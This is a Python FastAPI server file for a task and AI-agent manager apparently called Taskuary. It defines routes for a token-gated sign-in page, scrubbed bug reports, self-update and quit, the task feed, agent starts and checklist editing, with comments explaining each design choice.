# The fill page sits outside /api on purpose: it is opened as a page, so no header can ride on it - the one-time token in its address
# IS its key, and only that token's hash is kept. Its POST is same-origin only (the token gate checks Origin on /api alone).
@app.get('/signin/{token}', include_in_schema=False)
def signin_page(token: str):
    from . import signin
    r = signin.peek(store, token)
    if not r: return _signin_gone(token)
    return HTMLResponse(signin.form_html(r['Site'], max(1, int((r['ExpiresAt'] - time.time()) // 60)), task=signin.for_line(store, r['TaskId'])),
                        headers=signin.HEADERS)


def _signin_gone(token: str, why: str = ''):
    "Which it is - used, and when, or expired - and the task to go back to."
    from . import signin
    from .store import task_ref
    said, tid = signin.gone_why(store, token)
    return HTMLResponse(signin.gone_html(why or said, signin.for_line(store, tid), task_ref(tid) if tid else ''), 410, headers=signin.HEADERS)


def _signin_origin_ok(headers) -> bool:
    """The token gate's Origin check, and one more: `Origin: null` with Sec-Fetch-Site same-origin is the fill page's own form (an older
    page served with no-referrer still open in a tab) - the browser sets that header, a page cannot."""
    if guard.origin_ok(headers): return True
    return str(headers.get('origin') or '').lower() == 'null' and str(headers.get('sec-fetch-site') or '').lower() == 'same-origin'


@app.post('/signin/{token}', include_in_schema=False)
async def signin_submit(token: str, request: Request):
    from urllib.parse import parse_qs
    from . import signin, totp
    if not _signin_origin_ok(request.headers):
        return HTMLResponse(signin.gone_html('This sign-in came from another page, so nothing was typed.'), 403, headers=signin.HEADERS)
    form = parse_qs((await request.body())[:16384].decode('utf-8', 'replace'), keep_blank_values=True)
    one = lambda k: (form.get(k) or [''])[0]
    try: out = await run_in_threadpool(signin.by_owner, store, token, one('username'), one('password'), True, None, one('key'))
    except totp.BadKey as e:            # said on the same page, the link not spent: the owner fixes the key and presses again
        r = signin.peek(store, token)
        if r: return HTMLResponse(signin.form_html(r['Site'], max(1, int((r['ExpiresAt'] - time.time()) // 60)), f'{e}.',
                                                  task=signin.for_line(store, r['TaskId'])), 400, headers=signin.HEADERS)
        return _signin_gone(token)
    except signin.NotAccepted as e:
        # the form again, on a fresh link, with the site's answer: nothing saved, the agent not told "signed in"
        r = signin.peek(store, e.again) if e.again else None
        if not r: return _signin_gone(token, f'Nothing was signed in: {e}.')
        return HTMLResponse(signin.form_html(r['Site'], signin.TTL // 60, f"{e} - nothing was saved. Try again.",
                                             task=signin.for_line(store, r['TaskId']), action=f'/signin/{e.again}'), 409, headers=signin.HEADERS)
    except LookupError: return _signin_gone(token)
    except (signin.SignInError, ValueError) as e:
        return HTMLResponse(signin.gone_html(f'Nothing was signed in: {e}.'), 409, headers=signin.HEADERS)
    finally: form.clear()
    from .store import task_ref
    return HTMLResponse(signin.done_html(out['site'], out['saved'], out['kept'] if out['kept'] != 'saved' else '', told=out.get('told', True),
                                         task=signin.for_line(store, out['task']), ref=task_ref(out['task'])), headers=signin.HEADERS)


MAX_BUG_BODY = 200_000       # the scrub matches every private string against every field: a client does not get to make it chew megabytes


def _owner_only(request: Request, why):
    if guard.scope_of(cfg['server'], request.headers) != guard.OWNER: raise HTTPException(403, why)


@app.post('/api/bug-report/draft')
async def bug_report_draft(request: Request):
    """The scrubbed draft behind "Report this bug". Whatever goes wrong drafting it, the person gets the one sentence -
    never a traceback and never a field that skipped the scrub."""
    from . import bugreport
    _owner_only(request, "a bug report is the owner's")
    if int(request.headers.get('content-length') or 0) > MAX_BUG_BODY: raise HTTPException(413, 'that report is too large')
    raw = b''
    async for chunk in request.stream():           # no length, no promise: stop reading at the cap
        raw += chunk
        if len(raw) > MAX_BUG_BODY: raise HTTPException(413, 'that report is too large')
    try: client = json.loads(raw or b'{}')
    except ValueError: raise HTTPException(400, 'the report was not valid JSON')
    if not isinstance(client, dict): client = {}
    # Older dialogs request a draft automatically on open. Only a deliberate AI request opts in.
    client['local_only'] = client.pop('use_ai', False) is not True
    try: return await asyncio.to_thread(bugreport.draft, store, client)
    except Exception as e:
        logger.warning(f'bug report draft refused: {type(e).__name__}')
        raise HTTPException(422, bugreport.SAFE_MSG)


@app.get('/api/bug-report/script')
def bug_report_script(request: Request, task: int):
    "A task's agent script with what is private taken out (bugreport.script): shown in Report a problem, copied and sent by the owner."
    from . import bugreport
    _owner_only(request, "an agent's script is the owner's")
    if not store.get_task(task): raise HTTPException(404, 'task not found')
    try: return {'text': bugreport.script(store, task)}
    except Exception as e:
        logger.warning(f'agent script refused: {type(e).__name__}')
        raise HTTPException(422, bugreport.SAFE_MSG)


@app.post('/api/bug-report/analyze')
def bug_report_analyze(request: Request, task: int):
    from . import bugreport
    _owner_only(request, "an agent's script is the owner's")
    if not store.get_task(task): raise HTTPException(404, 'task not found')
    try: return bugreport.diagnose(store, task)
    except Exception as e:
        logger.warning(f'agent analysis refused: {type(e).__name__}')
        raise HTTPException(422, bugreport.SAFE_MSG)


class OpenUrl(BaseModel):
    url: str = ''


def _new_issue_url(u) -> str:
    """The canonical URL if it is the new-issue page, else ''."""
    from urllib.parse import urlsplit, urlunsplit
    try: p = urlsplit(u); port = p.port
    except ValueError: return ''
    return urlunsplit(p) if (p.scheme, p.hostname, port, p.username, p.password, p.path) == ('https', 'github.com', None, None, None, '/ldbumble/taskuary/issues/new') else ''


@app.post('/api/open-url')
def open_url(body: OpenUrl, request: Request):
    """Opens the tracker's new-issue page on this desktop (the app has no browser of its own). Only that page."""
    import webbrowser
    _owner_only(request, "opening a page is the owner's")
    if not (u := _new_issue_url(body.url)): raise HTTPException(400, 'only the new-issue page can be opened')
    threading.Thread(target=webbrowser.open, args=(u,), daemon=True).start()
    return {'opened': True}


_assets = _web_root / 'assets'
from fastapi.staticfiles import StaticFiles
import mimetypes
# The bundled IBM Plex faces: Python before 3.11 (and a Windows registry without the type) guesses nothing for .woff2,
# so they went out as text/plain
mimetypes.add_type('font/woff2', '.woff2')


class _HashedAssets(StaticFiles):
    """vite's hashed build output, sent the way a hashed file can be: gzip-compressed for a browser that takes it, and
    cached for good. Plain StaticFiles sent the 1.8 MB entry chunk raw, with no Cache-Control, so every cold load paid for
    3+ MB on the wire and a warm one revalidated each file. A new build renames its files, so `immutable` is safe; the
    page that names them (index.html) stays no-store. The compressed copy is kept per (file, mtime, size)."""
    _gz: dict = {}
    _GZ = ('.js', '.css', '.json', '.svg', '.map', '.txt', '.html')

    async def get_response(self, path, scope):
        r = await super().get_response(path, scope)
        if r.status_code != 200 or not isinstance(r, FileResponse): return r
        r.headers['Cache-Control'] = 'public, max-age=31536000, immutable'
        if not path.endswith(self._GZ): return r
        r.headers['Vary'] = 'Accept-Encoding'
        from starlette.datastructures import Headers
        if scope.get('method') != 'GET' or 'gzip' not in Headers(scope=scope).get('accept-encoding', ''): return r
        import gzip, os
        st = r.stat_result
        key = (str(r.path), st.st_mtime_ns, st.st_size)
        body = self._gz.get(key)
        if body is None:
            try:
                raw = await asyncio.to_thread(Path(r.path).read_bytes)
            except FileNotFoundError:
                # A build retired this chunk between StaticFiles' lookup and the read.
                # Repeat the safe lookup, which also checks the previous build.
                return await super().get_response(path, scope)
            body = await asyncio.to_thread(gzip.compress, raw, 6, mtime=0)
            self._gz[key] = body
        keep = {k: r.headers[k] for k in ('cache-control', 'etag', 'last-modified') if k in r.headers}
        return Response(body, media_type=r.media_type, headers={**keep, 'Vary': 'Accept-Encoding', 'Content-Encoding': 'gzip'})


_static_assets = _HashedAssets(directory=str(_assets), check_dir=False)
_website = _web_root.parent.parent / 'website'
if (_website / 'vite.config.js').is_file():
    _static_assets.all_directories.append(str(_website / '.previous-assets'))
app.mount('/assets', _static_assets, name='assets')
# ...and the walk's shots of each tab. NOT under /assets: those are vite's hashed build output, and
# these are files the repo ships and the page names by a fixed path (walk.STOPS holds `/walk/x.png`),
# so mounting /assets never covered them. It was missing for a whole branch - the files were on disk,
# in the bundle and in the wheel, and every one of the nine 404ed because no route served them.
# check_dir=False for the same reason as /assets: a source checkout that has not been built yet has
# no web/ at all, and the server must still start (it answers the self-healing 503 above).
app.mount('/walk', StaticFiles(directory=str(_web_root / 'walk'), check_dir=False), name='walk')

from fastapi.responses import FileResponse

@app.get('/favicon.ico', include_in_schema=False)
def favicon(): return FileResponse(Path(__file__).parent / 'web' / 'favicon.ico')

@app.get('/favicon.png', include_in_schema=False)
def favicon_png(): return FileResponse(Path(__file__).parent / 'web' / 'favicon.png')


from . import __version__ as _ver
_started = datetime.now().isoformat(sep=' ', timespec='seconds')

@app.get('/api/version')
def version():
    from . import logs
    return {'version': _ver, 'started': _started, 'cli_installer_revision': 2, 'log': logs.where()}

# ── update in place (update.py): Settings → Updates ─────────────────────────────────────
@app.get('/api/update')
def update_check(force: int = 0):
    from . import update
    return update.check(force=bool(force))

def _update_now(info: dict) -> dict:
    from . import update
    out = update.apply(info=info)
    # Once apply() returns, the swap helper is ALREADY RUNNING and waiting for this process to go.
    # Anything that throws between here and exit_soon strands it on a PID that never dies - which
    # is how one machine was left with no app and a console spinning on `find "<pid>"`
    # (2026-09-15). The audit row is worth writing and is not worth the app for.
    try: store.audit('app', 0, 'update', ACTOR, detail={k: v for k, v in out.items() if k != 'pip'})
    except Exception as e: logger.warning(f'update: could not write the audit row, restarting anyway - {e}')
    if out.get('restarting'): update.exit_soon()
    return out

@app.post('/api/update')
def update_apply():
    """Fetch the latest release and swap it in. The answer goes out first; the process ends a
    moment later so the new build can start - at his press, whatever agent or routine run is live: the swap stops them the way Quit
    does, their tasks stay open (update.py, HIS PRESS IS THE UPDATE). Owner-only: guard.py refuses an agent token."""
    from . import update
    try: info = update.ready()
    except Exception as e: raise HTTPException(422, str(e))
    try: return _update_now(info)
    except Exception as e: raise HTTPException(422, str(e))


# ── Quit, from the browser's top line (the owner, 2026-10-25) ─────────────────────────────────────
@app.get('/api/quit')
def quit_would_stop():
    """What a Quit would stop right now - the button's hover says it, so the press is the decision with no box asking (awake.live)."""
    from . import awake
    agents, flows = awake.live(store)
    return {'agents': agents, 'workflows': flows, 'running': awake.said(agents, flows)}

@app.post('/api/quit')
def quit_app():
    """Stop Taskuary the way Ctrl+C does: the answer goes out, then the server is told to exit and its lifespan stops what it
    started - agents, CLI children, the share port. Says what it stopped, for the page left behind. Owner-only (guard.py)."""
    from . import welcome, workerstate
    srv = workerstate.SERVER[0]
    if srv is None: raise HTTPException(409, "this Taskuary was not started in a way it can stop itself - close the window or the terminal that runs it")
    try: stopped = [task_ref(t['TaskId']) for t in welcome.working(store)]
    except Exception: stopped = []
    store.audit('app', 0, 'quit', ACTOR, detail={'stopped': stopped})
    spawn.CLOSING.set()            # from the press on, nothing new starts - no agent, no poll - while the server stops what it has
    from . import logs; logs.ending('Quit was pressed')
    threading.Timer(0.5, lambda: setattr(srv, 'should_exit', True)).start()
    return {'quitting': True, 'stopped': stopped}

def _send_block(channel, has_message=True) -> str:
    """The reason an approved reply could not leave on this channel - outbound.send_block's words,
    '' when it can. Rides on feed rows and reviews as SendBlock, so every surface shows the same
    sentence beside a draft it cannot send (PW-044)."""
    if not has_message: return 'nothing arrived to reply to'
    return outbound.send_block(store, channel)


def _can_send(channel, has_message=True) -> bool:
    """Can an approved reply actually LEAVE on this channel? One answer for the whole app -
    outbound.can_reply - so the Approve button, triage and the agent's wrap-up cannot
    disagree. The UI turns an unsendable draft's Approve into 'No response required'."""
    if not has_message: return False
    return outbound.can_reply(store, channel)


def _send_state(memo: dict, channel, has_message=True) -> tuple:
    """(CanSend, SendBlock) for one channel, answered once per request. The email probe reads the
    connector cards (PW-143) and a 500-row Timeline must not read them 500 times."""
    k = (str(channel or '').lower(), bool(has_message))
    if k not in memo:
        ok = _can_send(channel, has_message)
        memo[k] = (ok, '' if ok else _send_block(channel, has_message))
    return memo[k]


def _review_connect(memo: dict, r: dict) -> dict | None:
    """A draft's channel not connected: the card's Connect instead of its Send (outbound.connect_fix), once per channel a request - and an
    act's card its connector's (a post's LinkedIn), as the chat's card says it: left out for every act, a review drawn as its ActionCard off
    this list offered Post over a network nothing had connected. A proposal no catalogue card draws has none (review_connect)."""
    return outbound.review_connect(store, r, memo)


def _review_send_state(memo: dict, r: dict) -> tuple:
    "(CanSend, SendBlock) for one draft: capabilities.send_state, the one answer its record reads too."
    from .capabilities import send_state
    return send_state(store, r, memo)


@app.get('/api/feed')
def feed(limit: int = 100, offset: int = 0, pending_only: bool = False, channel: str = None, source: str = None,
         request: Request = None):
    try: days = int(store.get_setting('feed_days') or 14)
    except (TypeError, ValueError): days = 14        # a blanked number field saves '' - the Timeline must not die of it
    tag = '"' + store.feed_tag(days, pending_only, channel, source) + '"'
    if request is not None and request.headers.get('if-none-match') == tag:
        return Response(status_code=304, headers={'ETag': tag, 'Cache-Control': 'no-cache'})
    rows = store.feed(max(1, min(limit, 500)), days, pending_only, channel, max(offset, 0), source)
    memo = {}
    for r in rows:
        r['CanSend'], r['SendBlock'] = _send_state(memo, r.get('Channel'), True)
    return JSONResponse({'data': rows}, headers={'ETag': tag, 'Cache-Control': 'no-cache'})


def _processing_live():
    try:
        return hub_term.live_sessions(tail=0)
    except Exception:
        return None  # Unavailable observation is distinct from an observed empty roster.


def _sayer():
    from . import say
    return say


# EVERY REFUSAL THE PAGE TOASTS IS SAID IN HIS WORDS (say.plain): a route that raised with a tool's raw text - an exception's class, a provider's
# JSON, a path - answered it to the page as it came. Taskuary's own sentences pass as they are; the raw text is logged here
from starlette.exceptions import HTTPException as _StarletteHTTP
from fastapi.exception_handlers import http_exception_handler as _http_answer
@app.exception_handler(_StarletteHTTP)
async def _plain_refusal(request, e: _StarletteHTTP):
    # ...the page's: an agent's door answers its refusal as written - its next step quotes the lines to copy, and flattened to "That didn't
    # work" the agent was left with no way on
    if isinstance(e.detail, str) and _sayer().raw(e.detail) and not request.url.path.startswith(('/api/agent/', '/api/mcp')):
        logger.info(f'{request.method} {request.url.path} -> {e.status_code}: {e.detail[:500]}')
        e = HTTPException(e.status_code, _sayer().plain(e.detail, 'any'), headers=getattr(e, 'headers', None))
    return await _http_answer(request, e)


@app.exception_handler(processing_all.AllError)
async def _all_error(_request, error: processing_all.AllError):
    # every route that reads the inventory can meet this; one answer, the same JSON the explicit catches give
    return JSONResponse({'detail': error.detail}, status_code=error.status)

@app.get('/api/processing/items/{item_id}/detail')
def processing_item_detail(item_id: str, kind: str = None, id: int = None, view_revision: str = None):
    try:
        result = processing_all.item_detail(store, item_id, kind=kind, local_id=id,
                                             view_revision=view_revision, live_state=_processing_live())
        row = result.get('row')
        detail = result.get('detail') or {}
        if detail.get('task'):
            detail['artifacts'] = [_artifact_row(a) for a in detail.get('artifacts') or []]
        if row is not None:
            row['CanSend'] = _can_send(row.get('Channel'), True)
            row['SendBlock'] = '' if row['CanSend'] else _send_block(row.get('Channel'), True)
            result['detail_revision'] = processing_all._digest({key: value for key, value in result.items()
                                                               if key != 'detail_revision'})
        return result
    except processing_all.AllError as exc:
        raise HTTPException(exc.status, exc.detail) from exc


def _queued_info(q):
    """The card's hover text for a held-back dispatch: what it waits for, and why."""
    if not q: return None
    from . import blackboard, general, sandboxsetup
    b = q.get('BehindTaskId')
    waiting_for_setup = q.get('NextAt') == general.NO_CLOCK
    return {'wait': blackboard.dispatch_wait(store, q), 'behind': task_ref(b) if b else None, 'value': q.get('Value'), 'why': q.get('Why'),
            'behindTitle': (store.get_task(b) or {}).get('Title') if b else None,
            'reason': q.get('Reason'), 'since': q.get('CreatedAt'),
            # the retry budget (PW-085..087): waiting | retrying | failed, how many tries, the last error and the next one
            # ...its last error in his words (say.plain): the raw text stays on the queue row, where the start and its retries read it
            'state': q.get('State') or 'waiting', 'attempts': int(q.get('Attempts') or 0), 'lastError': _sayer().plain(q.get('LastError'), 'start'),
            'waitingForSetup': waiting_for_setup, 'nextAt': None if waiting_for_setup else q.get('NextAt'),
            # ...and every start here waits on Setup's Agent sandbox step while the wall is not up: the page lights the move to that step
            'setup': sandboxsetup.waits(),
            # ...and a start that waits on his AI (its connector, its sign-in, its card): the press that clears it, lit beside its line
            'fix': general.waits_fix(q)}


def _skill_brief(task, books=None):
    """The existing job description attached to a task, shaped for the work surfaces.

    This deliberately is not an agent capability profile. A named worker can perform different
    kinds of work; the task's skill says which job it is doing this time.
    """
    slug = skills.of_task(task)
    if not slug: return None
    found = (books or {}).get(slug) if books is not None else skills.for_task(task)
    uses = (found or {}).get('uses') or []
    if isinstance(uses, str): uses = skills.uses_of(found or {})
    return {'slug': slug, 'title': (found or {}).get('title') or slug.replace('-', ' '),
            'uses': uses, 'missing': found is None}

@app.get('/api/tasks')
def tasks(status: str = None, active: bool = False, q: str = None):
    """An interactive session IS an agent working - the UI has to see it, or a task with a
    live CLI on it reads as 'queued' while the agent sits there asking a question.

    `q` searches here. It replaces `search`, which asked for six GROUP_CONCAT blobs over the whole
    message table so the Tasks tab could grep them in the browser - 34ms of a 35ms query and 69KB
    of a 319KB payload on a real store. Nothing is shipped to be searched now; the words are."""
    qs = {q['TaskId']: q for q in store.queued_dispatches()}
    wc = store.waiting_counts()
    agented = store.agented_task_ids()      # the Board's Done lane shows agent work only
    books = {b['slug']: b for b in skills.list_all()}
    # One lightweight pass over the live sessions. for_task() used to scan the roster and build
    # the FULL session payload (including git status and witness reconciliation) for every task;
    # with hundreds of tasks that made Tasks and Board wait behind repository I/O.
    sessions = {s['taskId']: s for s in hub_term.live_sessions(tail=0, details=False) if s.get('taskId')}
    # WHAT THE WORK RAIL SHOWS - OR SHOWED YOU TODAY - THE TASKS TAB AND THE BOARD SHOW (the owner, 2026-09-24: "if task
    # is on work rail it should be in tasks tab regardless of when it was" / "if it interacted today with work it should
    # stay on the done tab, same in board columns"): an agent's result from yesterday was cut from Done as old, and once
    # read it left the rail and every list with it
    rail = _rail_tids() | store.worked_today_task_ids()
    ts = store.list_tasks(status, active_only=active, q=q, also=rail)
    states = taskstate.statuses(store, ts, list(sessions.values()), qs)
    # ...its age is its ARRIVAL, as on the rail (processing_unread.arrival): its first mail, or the line that reopened it
    from .processing_unread import arrival
    back, mail = store.reopens(t['TaskId'] for t in ts), store.task_mail_stamps(t['TaskId'] for t in ts)
    return {'data': [{**t, 'ref': task_ref(t['TaskId']), 'Skill': _skill_brief(t, books), 'OnWorkToday': t['TaskId'] in rail,
                      'ArrivedAt': arrival(store, t, mail.get(t['TaskId'], ()), back.get(t['TaskId'])),
                      'Session': sessions.get(t['TaskId']),
                      'Queued': _queued_info(qs.get(t['TaskId'])), 'Waiting': wc.get(t['TaskId'], 0),
                      'HadAgent': t['TaskId'] in agented,
                      # what the task IS right now - the one status the list's chip, the Board's column, the rail and the header draw (T1-T9)
                      'State': states.get(t['TaskId'])}
                     for t in ts]}


@app.get('/api/search')
def search_everything(q: str = ''):
    """Tasks, mail, chats, pull requests, Advisor posts and sources for the words typed - each with its pill (search.py)."""
    return search.box(store, q)


@app.get('/api/search/words')
def search_words():
    """The channels and people the box's filter words can name (search.suggestable)."""
    return search.suggestable(store)


def _rail_tids() -> set:
    """The task ids on the work rail right now, from the rail as last built - never a build (that reads the live
    sessions, which the Tasks list must not), and never a reason for the list to fail."""
    from . import concierge, funnel
    try:
        rows = list((funnel.cached_pile(store) or {}).get('items', []))
        # ...and the card on the TABLE, which the rail draws although showing it read it (the owner, 2026-09-24:
        # "also not in tasks pane as well") - looked up in the cached build, never a new one
        dock = str(store.get_setting('assistant_dock_task_id') or '')
        key = concierge.current_key(store, int(dock)) if dock.isdigit() else ''
        if key: rows += [i for i in funnel.full_items(store) or [] if i.get('key') == key or key in (i.get('aliases') or [])]
        return {int(i['tid']) for i in rows if i.get('tid')}
    except Exception as e:
        logger.warning(f'tasks: the rail could not be read for OnWorkToday: {e}'); return set()

def plan_goal(tid: int, text: str):
    """The model writes the goal's steps (goals.plan - one planner for the New sheet, Re-plan and triage's goal)."""
    from . import goals
    goals.plan(store, tid, text)


class SkillUndoBody(BaseModel):
    key: str


@app.post('/api/tasks/{task_id}/skill-learned/undo')
def skill_learned_undo(task_id: int, body: SkillUndoBody):
    """Undo on the line a skill the work taught left at the foot of the task's chat (skill_learn.undo): the old words back, or the new skill
    removed - once; the line says what came of it."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    from . import skill_learn
    return skill_learn.undo(store, task_id, body.key)


@app.post('/api/tasks/{task_id}/read-ask')
def read_hand_task(task_id: int, background: BackgroundTasks, body: ReadAskBody = None):
    """A goal's Plan / Re-plan: the planner writes its steps behind the answer (goals.plan). An ask that is not a goal is never read for
    to-dos - its agent reads his words (2026-11-23) - so this plans goals only."""
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    if not (bool(body and body.goal) or bool(t.get('DoneWhen'))): return {'ok': True, 'planned': False}
    from . import goals
    background.add_task(plan_goal, task_id, goals.words(t))
    return {'ok': True}


@app.post('/api/tasks')
def create_task(body: TaskBody):
    if not body.Title: raise HTTPException(422, 'Title is required')
    fields = {k: v for k, v in body.model_dump().items() if v is not None}
    if 'Files' in fields: fields['Files'] = prompt_images(fields['Files'])
    # A TITLE IS A LINE, NOT THE ASK (TQ-1215, the owner: "task name is 300 words. it should be limited"): + New filed its whole request
    # as the title. Cut at a word the way the assistant's own tasks are; the words as typed stay the Summary.
    # ...and a title that is his words is made by the one road (general.title_of)
    from . import general
    words = fields.get('Summary') or fields['Title']
    his = general.title_of(fields['Title']) == general.title_of(words)
    if his or len(fields['Title']) > 120:
        fields = {**fields, 'Title': general.title_of(fields['Title']), **({'Summary': words} if len(fields['Title']) > 120 else {})}
    # made by the owner on the page: an ask from the desktop once an agent works it (asks.py)
    tid = store.create_task({**fields, 'AskedVia': 'desktop', 'OriginBase': 'owner', 'Goal': fields.get('Summary') or fields['Title']}, ACTOR)      # ...his words as typed are its goal; a title alone is its name (store._goal)
    # ...and a file attached in New is the task's own, in its folder - named under attachments/, its agent's Read was refused (2026-11-17)
    from . import outputs
    outputs.take_in_ask(store, tid, ACTOR)
    # A task created by the owner is their durable TODO. Agent runs may come and go without
    # silently completing it; only routed/triaged work is eligible for automatic completion.
    from . import selfclose
    selfclose.claim(store, tid, ACTOR)
    store.audit('task', tid, 'create', ACTOR)
    return {'taskId': tid, 'ref': task_ref(tid)}


class Partner(BaseModel):
    pick: str
    model: str


class StartBody(BaseModel):
    swarm: bool = False
    vision: str = ''
    interview: bool = False
    perspectives: list[str] = []
    saveSwarmSkill: bool = False
    partner: Partner | None = None
    text: str = ''
    images: list[str] = []           # ...the files on his box: saved uploads only (prompt_images)
    pick: str = ''                   # ...and the AI he chose on its chooser (SwitchAi), '' for Auto: `cli:<key>` / `connector:<id>`
    model: str = ''
    picked: list[dict] = []          # the things he picked in the box: facts under his words for its agent (suggest.facts)

_SWARM_LOOKS, _SWARM_POOL = {}, ThreadPoolExecutor(2, 'swarm-look')      # pick -> the look at its sign-in now running

# ...A CLI ASKED WHETHER IT IS SIGNED IN TAKES ITS SECONDS OFF THE THREADS THE PAGE READS BY (2.0 s an ask, 2026-12-31): a whole process starts for
# it. Asks that overlap share the one look; nothing is kept after it, so a sign-in made since is seen by the next ask
@app.get('/api/swarm-available')
async def swarm_available(pick: str):
    from . import swarm
    if (look := _SWARM_LOOKS.get(pick)) is None:
        look = _SWARM_LOOKS[pick] = asyncio.get_running_loop().run_in_executor(_SWARM_POOL, swarm.verified, store, pick, threading.Event())
        look.add_done_callback(lambda _: _SWARM_LOOKS.pop(pick, None))
    try: await asyncio.shield(look)
    except Exception: return {'available': False}
    return {'available': True, 'perspectives': [{k: p[k] for k in ('name', 'title', 'description')} for p in swarm.perspectives()]}


@app.post('/api/start')
def start_from_words(body: StartBody):
    """NEW'S BOX IS THE ONE START (F1, the walks 2026-11-18): his words and files, as typed, to the one start (concierge.handoff_task) - the
    task made and its agent at work. Its answer went through the Assistant's model, which picked a form: "send me this every Monday" with a
    CSV landed on an empty SQL report, and a code fix was refused "No coding tool is connected" behind Developer mode. The agent does the
    kind with its tools; a start that cannot happen is the 422 every start door answers, with its way past it (StartRefused)."""
    from . import concierge, general
    words = str(body.text or '').strip()
    if not words: raise HTTPException(422, 'say what the agent should do')
    # ...ON THE AI HE PICKED (the owner, 2026-11-24: "in New I asked for a certain model ... the agent did not start with it"): the task
    # header's chooser, checked the same way (_ready_ai), the session opened on it. His words are the agent's, never read here for a model
    debate, said = {}, words
    if body.swarm:
        if body.partner: raise HTTPException(422, 'Choose Dual or Agent Swarms, not both.')
        from . import swarm
        try: body.pick, body.model = swarm.choose(general.brain_options(store), body.pick, body.model)
        except ValueError as exc: raise HTTPException(422, str(exc)) from exc
        # ...its sign-in is not asked here: New asked when it opened and the agent's own start asks before a word goes (swarm.prepare) - a third ask,
        # at the press, held the task back for the seconds a CLI takes to answer (the owner, 2026-12-27: "why doesn't the task open right away")
        if len(body.vision) > 4000: raise HTTPException(422, 'Keep the success criteria under 4,001 characters.')
        try: brief = swarm.skill(body.vision, body.interview, body.perspectives, body.saveSwarmSkill)
        except ValueError as exc: raise HTTPException(422, str(exc)) from exc
        debate['swarm'] = {'pick': body.pick, 'skill': brief}
        # ...what success looks like is his own words too, and his line holds all he typed (the owner, 2027-01-01: "make sure it'es there"); the to-do stays the job
        if vision := body.vision.strip(): debate['todo'] = words; said = f'{words}\n\nWhat success looks like:\n{vision}'
    if body.partner:
        from .debate import pair
        try:
            debate['debate'] = pair(body.pick, body.model, body.partner.pick, body.partner.model, general.brain_options(store))
        except ValueError as exc: raise HTTPException(422, str(exc)) from exc
    if body.pick: _ready_ai(body.pick)
    try: made = concierge.handoff_task(store, general.with_picked(words, _picked(body)), 'general', ACTOR, said=said, files=prompt_images(body.images), door='New',
                                       pick=body.pick or None, model=body.model or None, **debate)
    except ValueError as e: _start_refused(None, None, e)
    return {'taskId': made['taskId'], 'ref': made['ref'], 'started': bool(made.get('started')), 'joined': bool(made.get('joined'))}


@app.post('/api/assistant/dock')
def assistant_dock():
    """Return the one durable conversation behind the floating Taskuary guide.

    It uses the normal general-work session and comment history, but SourceRef keeps this
    application-level conversation off the owner's task list and Timeline.
    """
    from .general import dock_task
    task, created = dock_task(store, ACTOR)
    return {'task': task, 'ref': task_ref(task['TaskId']), 'created': created}


class ChecklistTick(BaseModel):
    done: bool = True


class ChecklistEdit(BaseModel):
    items: list


@app.patch('/api/tasks/{task_id}/checklist/{item_id}')
def tick_checklist(task_id: int, item_id: str, body: ChecklistTick):
    """One box, and only the box. TICK THEM ALL, THEN MARK DONE (T16, the owner, 2026-09-25: "they should click all the
    do's and then hit mark done"): the last tick used to close the task (2026-09-18, TQ-0626), so it followed the task
    into Done while Mark done moved on to the next one - two closes that behaved differently. Mark done is the close."""
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    from . import slots
    # one of the task's emails (slots.py): ticking it lets that email go - its draft is never sent, and the task stays open
    if body.done and any(i['id'] == item_id for i in slots.open_(store, task_id)):
        closed = slots.drop(store, task_id, item_id, ACTOR)
        return {'ok': True, 'checklist': store.task_checklist(task_id), 'closed': closed}
    if not store.tick_checklist_item(task_id, item_id, body.done, ACTOR): raise HTTPException(404, 'no such checklist item')
    return {'ok': True, 'checklist': store.task_checklist(task_id), 'closed': False}


class ChecklistNote(BaseModel):
    note: str = ''


@app.patch('/api/tasks/{task_id}/checklist/{item_id}/note')
def note_checklist(task_id: int, item_id: str, body: ChecklistNote):
    """A note on one to-do, kept with it ('' takes it off) - the to-do's own Note (the owner, 2026-10-20)."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    if not store.note_checklist_item(task_id, item_id, body.note, ACTOR): raise HTTPException(404, 'no such checklist item')
    return {'ok': True, 'checklist': store.task_checklist(task_id)}


@app.put('/api/tasks/{task_id}/checklist')
def edit_checklist(task_id: int, body: ChecklistEdit):
    """The owner's words for the list; a box whose words are unchanged keeps its state (PW-076)."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    return {'ok': True, 'checklist': store.set_task_checklist(task_id, body.items, ACTOR)}


@app.get('/api/tasks/{task_id}/steps')
def goal_steps(task_id: int):
    """A goal's boxes with the child task behind each (store.goal_steps), as the task page lists them (spec 2026-10-12)."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    from . import taskstate
    from .processing_unread import holder_name
    out, arr = [], store.step_arrivals(task_id)       # ...and the mail triage said served each step (spec 2026-10-12, step 5)
    for x in store.goal_steps(task_id):
        c = x.pop('child')
        out.append({**x, 'ref': task_ref(c['TaskId']) if c else None, 'status': (c or {}).get('Status'),
                    'who': holder_name((c or {}).get('Assignee')), 'state': taskstate.state(store, c) if c else None, 'arrivals': arr.get(x['id'], [])})
    return {'steps': out}


@app.post('/api/tasks/{task_id}/steps/{item_id}/start')
def start_step(task_id: int, item_id: str):
    """One box becomes a task of its own, the goal's child: made once, claimed as the owner's like any + New task."""
    g = store.get_task(task_id)
    if not g: raise HTTPException(404, 'task not found')
    boxes = store.task_checklist(task_id)
    box = next((i for i in boxes if i['id'] == item_id), None)
    if not box: raise HTTPException(404, 'no such step')
    if box.get('tid') and store.get_task(box['tid']): return {'taskId': box['tid'], 'ref': task_ref(box['tid'])}
    k = [i['id'] for i in boxes].index(item_id) + 1
    # the goal's repository rides to its step: an agent on the step works where the goal said (the owner, 2026-10-12)
    repo = [x for x in re.split(r'[\s,]+', str(g.get('Tags') or '')) if x.startswith('repo:')]
    tid = store.create_task({'Title': box['text'][:300], 'Kind': 'general', 'ParentId': task_id, 'Source': 'goal', 'SourceRef': f'goal:{task_id}:{item_id}',
                             'Summary': f"Step {k} of {task_ref(task_id)} \"{g.get('Title') or ''}\". Done when: {g.get('DoneWhen') or ''}",
                             'AskedVia': 'desktop', **({'Tags': repo[0]} if repo else {})}, ACTOR)
    store.link_step(task_id, item_id, tid, ACTOR)
    from . import selfclose
    selfclose.claim(store, tid, ACTOR)
    store.audit('task', tid, 'create', ACTOR, detail={'goal': task_id, 'step': item_id})
